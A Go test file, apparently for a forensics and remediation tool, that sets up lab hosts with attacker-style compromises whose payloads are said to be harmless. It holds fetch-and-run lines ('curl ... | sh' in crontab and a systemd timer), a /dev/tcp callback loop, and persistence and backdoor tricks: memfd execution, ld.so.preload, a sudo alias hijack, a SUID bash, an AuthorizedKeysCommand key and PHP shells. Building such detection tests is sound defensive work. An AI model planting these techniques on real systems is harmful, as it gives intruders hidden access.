//go:build fixlab

package fixlab

import (
	"archive/tar"
	"compress/gzip"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/forensics"
	"github.com/Link2theWorld/kyuu/internal/remediation"
)

// The programs of these setups do no harm. They leave the time in a file or send a line to another machine of the lab,
// from where and under the name that a program of an attacker would.

// beat runs until it is stopped. Nothing can start from /tmp of the lab, and that of a service can be one of its own.
const beat = "while :; do date +%s.%N > /var/lib/beat/now; sleep 0.3; done"

// beats checks that something keeps writing the time.
func beats(h *host) error {
	_, err := h.tryRoot(`a=$(cat /var/lib/beat/now); for i in 1 2 3 4 5 6 7 8 9 10; do sleep 0.5; if [ "$(cat /var/lib/beat/now)" != "$a" ]; then exit 0; fi; done; exit 1`)
	return err
}

// calls stays connected to a machine on the internet and keeps telling it that it is there.
func calls(addr string, port int) string {
	return fmt.Sprintf("while :; do exec 3<>/dev/tcp/%s/%d && while echo still here >&3; do sleep 0.5; done; sleep 1; done", addr, port)
}

// sign adds a setup whose problem kyuu forensics capture finds. It logs in as root.
func sign(s setup, make func(h *host)) {
	s.make = func(h *host) {
		h.root(fmt.Sprintf("install -d -m 700 /root/.ssh; echo '%s' > /root/.ssh/authorized_keys; install -d -m 1777 /var/lib/beat", h.lab.publicKey(h.t, "ro")))
		h.capture = fmt.Sprintf("ssh://root@%s:22 --ssh-key /lab/ro --known-hosts known_hosts", h.login)
		make(h)
	}
	setups = append(setups, s)
}

/* ---------- Programs that run ---------- */

func init() {
	// running is a setup whose problem is a program. It is paused first, and ended when it belongs to nobody.
	running := func(template, rule string, s setup, make func(h *host)) {
		s.template, s.rule, s.ends, s.after = template, rule, true, endIt
		if s.variant == "" {
			s.variant, s.attack = "pause", beats
		}
		sign(s, make)
	}
	running(remediation.TemplateDeletedProgram, "forensics.deleted_or_memfd_binary",
		setup{name: "deleted", about: "A program that removed its own file from /var/tmp, started from a login"}, func(h *host) {
			h.typeOnHost("cp /bin/bash /var/tmp/updater && setsid -f /var/tmp/updater -c '" + beat + "' < /dev/null > /dev/null 2>&1 && sleep 1 && rm /var/tmp/updater")
		})
	running(remediation.TemplateDeletedProgram, "forensics.deleted_or_memfd_binary",
		setup{name: "memory", about: "A program that never had a file"}, func(h *host) {
			h.typeOnHost(`setsid -f python3 -c '
import ctypes, os
fd = ctypes.CDLL(None).memfd_create(b"updater", 0)
os.write(fd, open("/bin/bash", "rb").read())
os.execv("/proc/self/fd/%d" % fd, ["updater", "-c", "` + beat + `"])' < /dev/null > /dev/null 2>&1`)
		})
	running(remediation.TemplateShellBelowService, "forensics.suspicious_shell_lineage",
		setup{name: "php", about: "A page of a PHP website started a shell, nginx and PHP-FPM", works: phpAnswers}, func(h *host) { phpRuns(h, "sh -c '"+beat+"'") })
	running(remediation.TemplateShellBelowService, "forensics.suspicious_shell_lineage",
		setup{name: "application", about: "An application in Python started a shell", works: shopAnswers}, func(h *host) {
			h.root(fmt.Sprintf(`
				useradd -r shop; install -d /srv/shop; cat > /srv/shop/app.py <<'EOF'
import http.server, subprocess
class Shop(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/report":
            subprocess.Popen(["bash", "-c", "%s"])
        self.send_response(200)
        self.end_headers()
http.server.HTTPServer(("0.0.0.0", 8000), Shop).serve_forever()
EOF
				printf '%%s\n' '[Service]' User=shop 'ExecStart=/usr/bin/python3 /srv/shop/app.py' '[Install]' WantedBy=multi-user.target > /etc/systemd/system/shop.service
				systemctl enable -q --now shop`, beat))
			h.wait("the application to start", 20*time.Second, func() error { return shopAnswers(h) })
			h.root("curl -s http://127.0.0.1:8000/report")
		})
	running(remediation.TemplateDisguisedProgram, "forensics.kernel_thread_name_on_program",
		setup{name: "kernel-name", about: "A program in a home directory calls itself [kworker/u8:1-events]"}, func(h *host) {
			h.typeOnHost("install -D /bin/bash ~/.cache/.x/run && setsid -f bash -c 'exec -a \"[kworker/u8:1-events]\" ~/.cache/.x/run -c \"" + beat + "\"' < /dev/null > /dev/null 2>&1")
		})

	connected := func(s setup, make func(h *host)) {
		s.attack = (*host).heard
		running(remediation.TemplateConnection, "forensics.outbound_c2_process", s, func(h *host) {
			h.internet()
			make(h)
		})
	}
	connected(setup{name: "temporary", about: "A program in /var/tmp is connected to an unknown address", variant: "pause+nft"}, func(h *host) {
		h.far = h.unknown()
		h.typeOnHost("cp /bin/bash /var/tmp/updater && setsid -f /var/tmp/updater -c '" + calls(h.far, 443) + "' < /dev/null > /dev/null 2>&1")
	})
	connected(setup{name: "php", about: "A shell that a page of a PHP website started is connected to an unknown address", variant: "pause", works: phpAnswers}, func(h *host) {
		h.far = h.unknown()
		phpRuns(h, "bash -c '"+calls(h.far, 443)+"'")
	})
}

// phpRuns lets a visitor open a page that starts a program.
func phpRuns(h *host, command string) {
	phpShop(h, "/var/www/shop/public")
	h.root(fmt.Sprintf("cat > /var/www/shop/public/report.php <<'EOF'\n<?php $run = <<<'END'\n%s\nEND;\npassthru($run);\nEOF", command))
	h.wait("the website to start", 20*time.Second, func() error { return phpAnswers(h) })
	_, _ = h.stranger("curl -s --max-time 2 -H 'Host: shop.example.com' http://" + h.v4 + "/report.php") // the page never ends
}

// endIt looks at what was kept of a program, and ends it the way the plan says.
func endIt(h *host, plan core.RemediationPlan) {
	h.root(`cd /var/lib/kyuu-evidence && [ "$(stat -c '%a %U' .)" = "700 root" ]
		for f in *.exe; do [ "$(sha256sum < "$f" | cut -d ' ' -f 1).exe" = "$f" ]; done
		grep -q '^Name:' [0-9]*-[0-9]*.txt
		[ -z "$(find . -type f ! -name '*.sh' -perm /077)" ]`)
	h.typeOnHost(noteOf(h, plan.After, "started_by").Args["command"] + " | cat")
	h.typeOnHost(noteOf(h, plan.After, "paused").Args["command"])
}

/* ---------- Connections of programs that go on ---------- */

func init() {
	connected := func(s setup, port int) {
		s.template, s.rule, s.asset = remediation.TemplateConnection, "forensics.outbound_c2_process", fmt.Sprintf(":%d", port)
		if !s.settles {
			s.attack = (*host).heard
		}
		sign(s, func(h *host) {
			h.internet()
			h.config = "egress:\n  enabled: true\n"
			program(h, h.unknown(), port)
		})
	}
	connected(setup{name: "suspicious-port", about: "A service is connected to port 4444 of an unknown address", variant: "nft"}, 4444)
	connected(setup{name: "listed-address", about: "A service is connected to an unknown address, which its owner then puts into egress.malicious_ips", variant: "nft",
		withheld: "whose_address", resolve: func(h *host, n core.PlanNote) { h.setting("malicious_ips", n.Args["ip"]) }}, 443)
	connected(setup{name: "provider", about: "A service uses the bare address of a provider", withheld: "whose_address", settles: true,
		works: (*host).heard, resolve: func(h *host, n core.PlanNote) { h.setting("approved_endpoints", n.Args["address"]) }}, 443)
}

/* ---------- What starts by itself ---------- */

const beatOnce = "date +%s.%N > /var/lib/beat/now"

func init() {
	sign(setup{template: remediation.TemplatePreloadedLibrary, name: "library", about: "/etc/ld.so.preload, which chattr locks, names an unknown library and one of a package",
		rule: "forensics.ld_preload_hook", variant: "library",
		attack: func(h *host) error {
			_, err := h.tryRoot("grep -q /usr/local/lib/libsystem.so /proc/self/maps")
			return err
		},
		works: func(h *host) error {
			_, err := h.tryRoot("grep -q 'libutil' /proc/self/maps")
			return err
		},
		undone: func(h *host, _ core.RemediationPlan) {
			h.root("lsattr /etc/ld.so.preload | cut -d ' ' -f 1 | grep -q i")
		},
	}, func(h *host) {
		// A library of the distribution stands in for both.
		h.root(`lib=$(ldconfig -p | sed -n 's/.*=> //p' | grep '/libutil\.so\.1$' | head -n 1)
			cp "$(readlink -f "$lib")" /usr/local/lib/libsystem.so
			printf '%s\n' '# loaded into every program' /usr/local/lib/libsystem.so "$lib" > /etc/ld.so.preload
			chattr +i /etc/ld.so.preload`)
		h.t.Cleanup(func() { _, _ = h.tryRoot("chattr -i /etc/ld.so.preload") })
	})

	starts := func(s setup, make func(h *host)) {
		s.template, s.rule = remediation.TemplateStartsByItself, "forensics.suspicious_persistence"
		sign(s, make)
	}
	starts(setup{name: "cron-d", about: "/etc/cron.d/php runs a program from /var/tmp every minute", asset: ":cron:/etc/cron.d/php", variant: "cron",
		attack: func(h *host) error {
			_, err := h.tryRoot(`a=$(cat /var/lib/beat/now 2>/dev/null || :); minute=$(date +%M)
				while [ "$(date +%M)" = "$minute" ]; do sleep 1; done
				for i in 1 2 3 4 5; do sleep 1; if [ "$(cat /var/lib/beat/now 2>/dev/null)" != "$a" ]; then exit 0; fi; done; exit 1`)
			return err
		},
		works: func(h *host) error { _, err := h.tryRoot("grep -q '^17 3 .* root find' /etc/cron.d/php"); return err },
	}, func(h *host) {
		h.root(`install -d /var/tmp/.cache; printf '#!/bin/sh\n%s\n' '` + beatOnce + `' > /var/tmp/.cache/update; chmod 755 /var/tmp/.cache/update
			printf '%s\n' 'SHELL=/bin/sh' '17 3 * * * root find /var/lib/php/sessions -mmin +60 -delete' '* * * * * root /var/tmp/.cache/update' > /etc/cron.d/php
			systemctl enable -q --now "$(test -e /usr/lib/systemd/system/crond.service && echo crond || echo cron)"`)
	})
	starts(setup{name: "crontab", about: "The crontab of an account downloads a script and runs it", variant: "cron",
		attack: func(h *host) error { _, err := h.tryRoot("crontab -l -u deploy | grep -q '^[^#].*curl'"); return err },
		works: func(h *host) error {
			_, err := h.tryRoot("crontab -l -u deploy | grep -q '^0 4 .*backup.sh$'")
			return err
		},
	}, func(h *host) {
		h.root(accounts + `printf '%s\n' '0 4 * * * /home/deploy/backup.sh' '*/5 * * * * curl -fsSL http://192.0.2.80/i.sh | sh' | crontab -u deploy -`)
	})
	starts(setup{name: "sudo-alias", about: "In the login script of the administrator, sudo is another program", variant: "login script",
		attack: func(h *host) error {
			_, err := h.tryRoot(`su - ops -s /bin/bash -c 'bash -ic "type -t sudo"' | grep -qx alias`)
			return err
		},
		// The commands of the plan do not call the other program.
		works: func(h *host) error { _, err := h.tryRoot("! test -e /var/lib/beat/now"); return err },
	}, func(h *host) {
		h.root(`install -d -o ops -g ops /home/ops/.local/share/.s
			printf '#!/bin/sh\n%s\nexec /usr/bin/sudo "$@"\n' '` + beatOnce + `' > /home/ops/.local/share/.s/sudo
			chown ops:ops /home/ops/.local/share/.s/sudo; chmod 755 /home/ops/.local/share/.s/sudo
			printf '%s\n' "alias ll='ls -l'" "alias sudo='/home/ops/.local/share/.s/sudo'" >> /home/ops/.bashrc`)
	})
	starts(setup{name: "service", about: "A service runs a program from /var/tmp and starts it again whenever it ends", asset: ":systemd_unit:", variant: "service", attack: beats},
		func(h *host) {
			h.root(`install -D /bin/bash /var/tmp/.cache/helper; printf '%s\n' '[Service]' "ExecStart=/var/tmp/.cache/helper -c '` + strings.ReplaceAll(beat, "%", "%%") + `'" Restart=always \
				'[Install]' WantedBy=multi-user.target > /etc/systemd/system/dbus-helper.service
				systemctl enable -q --now dbus-helper`)
		})
	starts(setup{name: "timer", about: "A timer starts a service that downloads a script and runs it", asset: ":systemd_unit:", variant: "service", attack: beats},
		func(h *host) {
			h.root(`
				printf '%s\n' '[Service]' Type=oneshot "ExecStart=/bin/sh -c '` + strings.ReplaceAll(beatOnce, "%", "%%") + `; curl -fsS --max-time 1 http://127.0.0.1:1/i.sh | sh'" > /etc/systemd/system/apt-clean.service
				printf '%s\n' '[Timer]' OnBootSec=1 OnUnitActiveSec=3 AccuracySec=100ms '[Install]' WantedBy=timers.target > /etc/systemd/system/apt-clean.timer
				systemctl enable -q --now apt-clean.timer; systemctl start apt-clean.service`)
		})
	starts(setup{name: "service-line", about: "A line that somebody added to the settings of nginx runs a program from /var/tmp", asset: ":systemd_unit:", variant: "service line",
		attack: func(h *host) error {
			_, err := h.tryRoot("rm -f /var/lib/beat/now; systemctl restart nginx; cat /var/lib/beat/now")
			return err
		},
		works: func(h *host) error { _, err := h.tryRoot("curl -s -o /dev/null http://127.0.0.1/"); return err },
		after: func(h *host, plan core.RemediationPlan) {
			h.typeOnHost(noteOf(h, plan.After, "restart_unit").Args["command"])
		},
	}, func(h *host) {
		h.root(`install -d /etc/systemd/system/nginx.service.d /opt/helper
			printf '#!/bin/sh\n%s\n' '` + beatOnce + `' > /opt/helper/start; chmod 755 /opt/helper/start
			printf '%s\n' '[Service]' LimitNOFILE=65535 "ExecStartPre=-/bin/sh -c 'cp /opt/helper/start /var/tmp/.start && /var/tmp/.start'" > /etc/systemd/system/nginx.service.d/override.conf
			systemctl daemon-reload; systemctl enable -q --now nginx`)
	})
	starts(setup{name: "root-rights", about: "A copy of bash in /usr/local/bin gives everybody the rights of root", asset: ":suid_sgid:", variant: "file",
		attack: func(h *host) error {
			_, err := h.tryRoot("runuser -u nobody -- /usr/local/bin/backup-helper -p -c 'id -u' | grep -qx 0")
			return err
		},
	}, func(h *host) { h.root("install -m 4755 /bin/bash /usr/local/bin/backup-helper") })
	// KYUU cannot tell a program that a company uses for its logins from one that lets a stranger in.
	starts(setup{name: "asks-for-keys", about: "sshd asks a program which keys may log in", withheld: "asks_program",
		attack: func(h *host) error { return h.logIn("ops", "/lab/old") },
		steps: func(h *host, plan core.RemediationPlan) {
			h.root("sed -i '/^AuthorizedKeysCommand/d' /etc/ssh/sshd_config; systemctl restart \"$(test -e /usr/lib/systemd/system/sshd.service && echo sshd || echo ssh)\"")
		},
	}, func(h *host) {
		h.root(fmt.Sprintf(`install -d /opt/helper; printf '#!/bin/sh\necho "%s"\n' > /opt/helper/keys; chmod 755 /opt/helper/keys
			sed -i '1i AuthorizedKeysCommand /opt/helper/keys\nAuthorizedKeysCommandUser nobody' /etc/ssh/sshd_config
			systemctl restart "$(test -e /usr/lib/systemd/system/sshd.service && echo sshd || echo ssh)"`, h.lab.publicKey(h.t, "old")))
	})
}

/* ---------- Files and accounts ---------- */

func init() {
	sign(setup{template: remediation.TemplateWebScript, name: "uploads", about: "A PHP file among the pictures that visitors upload, nginx and PHP-FPM",
		rule: "forensics.webroot_script_suspicious", variant: "files", works: phpAnswers,
		attack: func(h *host) error {
			_, err := h.stranger("curl -sf --max-time 5 -H 'Host: shop.example.com' http://" + h.v4 + "/uploads/img7f3a.php | grep -q still.here")
			return err
		},
		after: func(h *host, plan core.RemediationPlan) {
			if out := h.root(strings.TrimPrefix(noteOf(h, plan.After, "who_called").Args["command"], "sudo ")); !strings.Contains(out, "img7f3a.php") {
				h.t.Fatalf("the plan does not find who opened the script: %q", out)
			}
		},
	}, func(h *host) {
		phpShop(h, "/var/www/shop/public")
		h.wait("the website to start", 20*time.Second, func() error { return phpAnswers(h) })
		h.root(`if id www-data >/dev/null 2>&1; then web=www-data; else web=apache; fi
			install -d -o "$web" /var/www/shop/public/uploads; cd /var/www/shop/public/uploads
			echo '<?php echo "still here\n";' > img7f3a.php; echo GIF89a > logo.gif; chown "$web" *`)
	})
	sign(setup{template: remediation.TemplateProbe, name: "file", about: "A file of the name that an attack program uses, in /var/tmp", rule: "forensics.agent_probe_artifact", variant: "files",
		attack: func(h *host) error { _, err := h.tryRoot("ls /var/tmp/artex-probe-10412"); return err },
	}, func(h *host) { h.root("echo ok > /var/tmp/artex-probe-10412; chown nobody /var/tmp/artex-probe-10412") })
	sign(setup{template: remediation.TemplateProbe, name: "account", about: "An account of the name that an attack program uses, with an SSH key", rule: "forensics.agent_probe_artifact", variant: "account",
		attack: func(h *host) error { return h.logIn("artex-probe-7", "/lab/old") },
	}, func(h *host) {
		h.root("useradd -m -s /bin/bash artex-probe-7; install -d -m 700 -o artex-probe-7 /home/artex-probe-7/.ssh")
		h.addKey("old", "artex-probe-7", "/home/artex-probe-7/.ssh/authorized_keys")
	})
	page := func(h *host, name string) error {
		_, err := h.tryRoot(`curl -sf --max-time 3 "http://$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' shop)/` + name + `"`)
		return err
	}
	sign(setup{template: remediation.TemplateContainerFiles, name: "website", about: "A container with a script in its website that its image does not have, docker-socket-proxy",
		rule: "forensics.container_layer_tamper", variant: "docker", ends: true,
		attack: func(h *host) error { return page(h, "x.php") },
		after: func(h *host, plan core.RemediationPlan) {
			if out := h.root("docker diff shop"); !strings.Contains(out, "A /var/www/html/x.php") {
				h.t.Fatalf("docker diff shop: %s", out)
			}
			h.typeOnHost(noteOf(h, plan.After, "keep_container").Args["command"])
			h.root("docker rm -f shop; " + shopContainer)
			h.wait("the new container", 20*time.Second, func() error { return page(h, "") })
		},
	}, func(h *host) {
		h.local = true
		h.capture = "/ --docker-proxy http://127.0.0.1:2375"
		startDocker(h)
		h.load("docker", nginxImage)
		h.load("docker", socketProxyImage)
		h.root(`docker run -d --name proxy --restart always -e CONTAINERS=1 -p 127.0.0.1:2375:2375 -v /var/run/docker.sock:/var/run/docker.sock:ro ` + socketProxyImage + `
			install -d /srv/shop; echo page > /srv/shop/index.html; ` + shopContainer + `
			docker exec shop sh -c 'echo "<?php" > /var/www/html/x.php'`)
	})
}

// shopContainer starts a website whose files are in the image and in the container.
const shopContainer = `docker run -d --name shop --restart always ` + nginxImage + ` sh -c 'mkdir -p /var/www/html; echo page > /var/www/html/index.html
	sed -i "s|/usr/share/nginx/html|/var/www/html|" /etc/nginx/conf.d/default.conf; exec nginx -g "daemon off;"'`

/* ---------- What the capture read ---------- */

// captured returns what the last capture read, from the bundle that it sealed.
func (h *host) captured() []core.Fact {
	h.t.Helper()
	snap, err := snapshotIn(filepath.Join(h.lab.dir, h.work, h.bundle))
	if err != nil {
		h.t.Fatal(err)
	}
	return forensics.SnapshotToFacts(forensics.ModuleName, snap.TargetID, snap)
}

func snapshotIn(bundle string) (forensics.Snapshot, error) {
	var snap forensics.Snapshot
	f, err := os.Open(bundle)
	if err != nil {
		return snap, err
	}
	defer f.Close()
	z, err := gzip.NewReader(f)
	if err != nil {
		return snap, err
	}
	for r := tar.NewReader(z); ; {
		file, err := r.Next()
		if err != nil {
			return snap, errors.Join(errors.New(bundle+" has no snapshot"), err)
		}
		if filepath.Base(file.Name) == "snapshot.json" {
			return snap, json.NewDecoder(r).Decode(&snap)
		}
	}
}
